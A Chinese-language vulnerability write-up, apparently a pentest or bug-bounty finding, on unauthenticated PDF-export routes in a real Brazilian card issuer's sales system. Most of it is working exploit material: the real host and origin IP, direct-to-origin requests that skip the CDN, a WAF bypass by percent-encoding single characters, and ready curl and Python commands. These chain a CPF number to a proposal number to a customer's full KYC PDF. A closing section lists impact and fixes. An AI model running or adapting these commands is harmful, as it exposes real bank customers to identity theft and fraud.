# bcpamat 匿名提案书 PDF 导出（零鉴权，完整客户 PII）

同族前置侦察/队列列举见条目 `bradescard-bcpamat-vendas-fila-impressao-unauth-pii-pan`（finding #1386）；
本条是**同一根因下的四条利用路由**：从「读队列 JSON」升级为「按提案号/CPF 让服务端生成并下发客户纸质合同 PDF」。
其中 PACDesmat / PACDesmatAsPDF / PACByte 三条来自 finding #1396，PACS 来自 finding #1389，本条已合并。

## 1. 前置条件

- 直达源站：`--resolve <host>:443:<ORIGIN_IP>`（本例 200.155.84.122），绕过 Akamai 边缘。
- 本机有系统代理/代理池时必须 `--noproxy '*'`（Python `trust_env=False`），否则拿到代理页的假 200 —— 本类误判第一来源。
- 零 Cookie / 零 Authorization / 无需登录态或会话。
- 一个有效提案号（`nrPropostaCartaoParc`，14 位左右），或直接一个 CPF（见第 4 节）。

## 2. 路由族（全部匿名可用）

公共前缀：`/vendas/impressao-proposta-adesao/`

| # | 方法 | 路径模板 | 参数段数 | 响应 |
|---|---|---|---|---|
| A | GET | `getImprimirArquivoPACDesmat/{origem}/{tipoPdv}/{pdv}/{proposta}/{tipoProposta}/{tiposProposta}/{usuario}/{formato}/{isSMS}/{cpf}/{arquivo}/{tipoMsgAceite}/{isDesmat}/{codTipoSegurado}/{cpfSegurado}` | 15 | 直接 `application/pdf` |
| B | GET | `getImprimirArquivoPACDesmatAsPDF/{origem}/{tipoPdv}/{pdv}/{proposta}/{tipoProposta}/{tiposProposta}/{usuario}/{formato}/{isSMS}/{cpf}/{arquivo}/{tipoMsgAceite}/{isDesmat}/{codTipoSegurado}` | 14 | 直接 PDF；**字面被 F5 ASM 403，单字符编码即绕** |
| C | POST | `imprimirArquivoPACByte`（JSON DTO） | — | `{"arquivo":"<base64 PDF>"}` |
| D | GET | `getImprimirArquivoPACS/{origem}/{tipoPdv}/{pdv}/{proposta}/{tipoProposta}/{tiposProposta}/{usuario}/{formato}/{isSMS}/{data}/{qtdAdicionais}/{hasTitularSSP}` | 12 | 直接 PDF |

实测可用参数值：

```
origem        = 145         # cdOrigemVendaCartaoPf
tipoPdv       = 1           # cdTipoPontoVenda
pdv           = 12101       # nrPontoVendaCartao
proposta      = <14 位提案号>
tipoProposta  = 1
tiposProposta = PROPOSTA
usuario       = x           # 未校验，纯装饰
formato       = PDF
isSMS         = false
cpf           = <11 位 CPF> # 不参与取数，填任意值仍返回提案号对应 PDF
arquivo       = x
tipoMsgAceite = 1
isDesmat      = true
codTipoSegurado = 0
cpfSegurado   = <11 位 CPF / false>
```

要点：
- `usuarioSolicitante` 不与任何会话比对，说明鉴权完全缺失。
- PACDesmat 的 `cpf` 位填入**他人** CPF，仍返回提案号 A 的 PDF → 说明取数键是提案号，CPF 段不参与鉴权。
- `tipoExportacaoArquivo` 只接受枚举内值；填 `XLS` → 500 `No enum constant TipoExportacaoArquivo.XLS`。

## 3. 复现命令

```bash
HOST=bcpamat.example.com          # 本例 bcpamat.bradescard.com.br
IP=<ORIGIN_IP>                    # 本例 200.155.84.122
H="$HOST:443:$IP"
PROPOSTA=<nrPropostaCartao>
CPF=<cpf11>

# A) PACDesmat —— 字面直接 200
curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
  "https://$HOST/vendas/impressao-proposta-adesao/getImprimirArquivoPACDesmat/145/1/12101/${PROPOSTA}/1/PROPOSTA/x/PDF/false/${CPF}/x/1/true/0/${CPF}" \
  -o "desmat_${PROPOSTA}.pdf" \
  -w '[%{http_code}] ct=%{content_type} size=%{size_download}\n' --max-time 40

# B) PACDesmatAsPDF —— 字面 403/170B，首字符编码后 200
curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
  "https://$HOST/vendas/impressao-proposta-adesao/getImprimirArquivoPACDesmatAsPDF/145/1/12101/${PROPOSTA}/1/PROPOSTA/x/PDF/false/${CPF}/x/1/true/0/false" \
  -o b_literal.pdf -w 'literal [%{http_code}] size=%{size_download}\n'

curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
  "https://$HOST/vendas/impressao-proposta-adesao/%67etImprimirArquivoPACDesmatAsPDF/145/1/12101/${PROPOSTA}/1/PROPOSTA/x/PDF/false/${CPF}/x/1/true/0/false" \
  -o "b_encoded_${PROPOSTA}.pdf" \
  -w 'encoded [%{http_code}] ct=%{content_type} size=%{size_download}\n'

# C) PACByte —— POST JSON，返回 base64
curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
  -H 'Content-Type: application/json' -X POST \
  "https://$HOST/vendas/impressao-proposta-adesao/imprimirArquivoPACByte" \
  --data-binary "{\"cdOrigemVendaCartaoPf\":145,\"cdTipoPontoVenda\":1,\"nrPontoVendaCartao\":12101,\"nrPropostaCartaoParc\":${PROPOSTA},\"tipoProposta\":1,\"tiposProposta\":[\"PROPOSTA\"],\"usuarioSolicitante\":\"x\",\"tipoExportacaoArquivo\":\"PDF\",\"isSMS\":false,\"data\":\"20260101\",\"qtdAdicionaisSuperprotegido\":0,\"hasTitularSSP\":false}" \
  -o byte_${PROPOSTA}.json -w '[%{http_code}] ct=%{content_type} size=%{size_download}\n'
python3 -c "
import json,base64,sys
d=json.load(open(sys.argv[1]))
open(sys.argv[2],'wb').write(base64.b64decode(d['arquivo']))
print('decoded', len(base64.b64decode(d['arquivo'])))
" byte_${PROPOSTA}.json "byte_${PROPOSTA}.pdf"

# D) PACS —— 12 段
curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
  "https://$HOST/vendas/impressao-proposta-adesao/getImprimirArquivoPACS/145/1/12101/${PROPOSTA}/1/PROPOSTA/x/PDF/false/20260101/0/false" \
  -o "pacs_${PROPOSTA}.pdf" -w '[%{http_code}] ct=%{content_type} size=%{size_download}\n'

# 统一校验
for f in desmat_*.pdf b_encoded_*.pdf byte_*.pdf pacs_*.pdf; do
  echo "== $f"; file "$f"
  python3 -c "
import pypdf,sys
r=pypdf.PdfReader(sys.argv[1]); print('pages',len(r.pages))
print(r.pages[0].extract_text()[:600])" "$f"
done
```

实测回显形态（体积/页数为实测，PII 已脱敏）：

```
A PACDesmat       [200] ct=application/pdf size=433288   4 页
A 换第二客户      [200] ct=application/pdf size=172201   4 页
B 字面            [403] ct=text/html      size=170       "HTTP Request denied!"
B %67 编码        [200] ct=application/pdf size=433288   4 页（同一份 PII PDF）
C PACByte         [200] ct=application/json size=578386  {"arquivo":"JVBERi0xLjUK..."} → 433779B PDF
D PACS            [200] ct=application/pdf size=433779 / 172687
```

PDF 文本中可出现（即判据字段族）：

```
Nome: <CUSTOMER_NAME>            Nome da Mãe: <MOTHER_NAME>
CPF: <CPF 11 位含校验位>          Data de Nascimento: <dd/mm/yyyy>
Sexo / Nacionalidade / Estado Civil: ...
E-mail: <EMAIL>
Logradouro: <STREET>, <NUMBER>   Bairro: <DISTRICT>
Cidade: <CITY>  UF: <UF>  CEP: <CEP>  Complemento: <...>
Celular: (<DDD>) <PHONE>         Telefone Residencial: (<DDD>) <PHONE>
Profissão: <JOB>                 Renda: R$ <AMOUNT>
Produto: <CARD PRODUCT>          Limite / Anuidade: ...
```

判据：**HTTP 200 + `content-type: application/pdf`（或 PACByte 的 JSON base64 解码后）+ 文件头 `%PDF-1.5` + 提取文本含 Nome/CPF/Renda/Logradouro 字段族**。
换 `proposta` 就能换到另一个真实客户的档案 → 属可按客户逐一复现的匿名导出面，不是单条样例。

## 4. 只给一个 CPF 的最短链（两步）

```bash
# ① CPF → 提案号 + 门店三元组（字面被 ASM 挡时把 c 编码成 %63）
curl -sk --noproxy '*' --resolve "$H" -A 'Mozilla/5.0' \
  "https://$HOST/vendas/cancelamentoProposta/%63onsultarPropostaPorCPF/${CPF}/145"
# → 200 {"nPpstaCataoPceri":<提案号>,"cSitPpstaCataoPceri":11,
#        "cdTipoPontoVenda":1,"nrPontoVenda":12101,"cdOrigemVenda":145, ...}

# ② 用①返回的四个值直接拼 PDF 路由（无需任何其他信息）
```

`cSitPpstaCataoPceri=11` = 已发卡，说明对象是真实已授信客户，不是测试数据。
`consultarPropostaPorCPF` 的 `origem` 不是都通：实测 `145` 返回 200，`1` / `100` 返回 204（无结果，不是鉴权失败）。
因此完整链为「**1 个 CPF → 2 个匿名请求 → 完整 PII PDF**」。

## 5. 攻击面枚举技巧

`/vendas/actuator/metrics/http.server.requests` 匿名可访问，其 `uri` tag 直接列出全部路由模板（含本条四条），`status` tag 中**没有 401/403**，`POST imprimirArquivoPACByte` 的 200 历史计数达 8766 —— 一次请求即可确认哪些端点从不做鉴权、以及哪些被实际大量调用。

## 6. 失败原因对照

| 现象 | 原因 / 处置 |
|---|---|
| 403, 170B, `Server: BigIP`, `HTTP Request denied!` | F5 ASM 字面量拦截；对方法名/路径段任一字符做单字符 `%XX`（如 `g`→`%67`、`c`→`%63`），保持浏览器 UA、降速 ≥1.4s |
| 200 但返回 HTML/JS | 未加 `--noproxy '*'`，拿到代理页（假阳性第一来源） |
| 204 No Content | 查询类端点参数组合无数据 / 门店三元组不匹配（如 PDF 路由用 100/2/99999）；**不代表未授权不存在** |
| 500 `ORA-01403: no data found` + `detail: Verificar formato do dado` | 把 CPF 填进了 PDF 路由的 `proposta` 位；PDF 路由只按提案号取数，CPF→提案号必须走 consultarPropostaPorCPF |
| 500 `No enum constant TipoExportacaoArquivo.XLS` | 导出格式超出枚举（只 PDF 等），可作参数探测回显 |
| 500 `ORA-06550` / `PLS-00306` | 存储过程签名不匹配，参数个数/类型错，仅泄露 DB 错误 |
| 直连超时/重置 | 源站 IP 变更或被限速；重新解析或临时走正常边缘 |

## 7. 影响与修复

- 一份 4 页 PDF = 完整 KYC 档案：身份（姓名/母亲姓名/CPF/出生日期/国籍/婚姻状况）+ 联系方式（邮箱/手机/住址）+ 财务（职业/月收入/额度）。可直接用于身份盗用、社工与精准诈骗，属 LGPD 高敏感数据。
- 可利用性门槛极低：四条路由任一即可；提案号可由同产品零鉴权队列接口批量给出，也能由 CPF 一步反查，形成「CPF→提案→PDF」完整匿名链。
- 修复要点：所有导出端点必须绑定操作员/收单门店的已认证会话并做提案归属校验，禁止以路径参数代替身份；`usuarioSolicitante` 不能作为唯一凭据；统一在控制器层做鉴权，而不是依赖前端不展示按钮；敏感文档导出加水印/审计/速率限制；F5 ASM 不能作为唯一控制（单字符编码即绕）；下线 actuator 对外暴露。
- 取证边界：拿到 **2 份不同客户的 200 + 字段族** 即可定论，不做批量导出。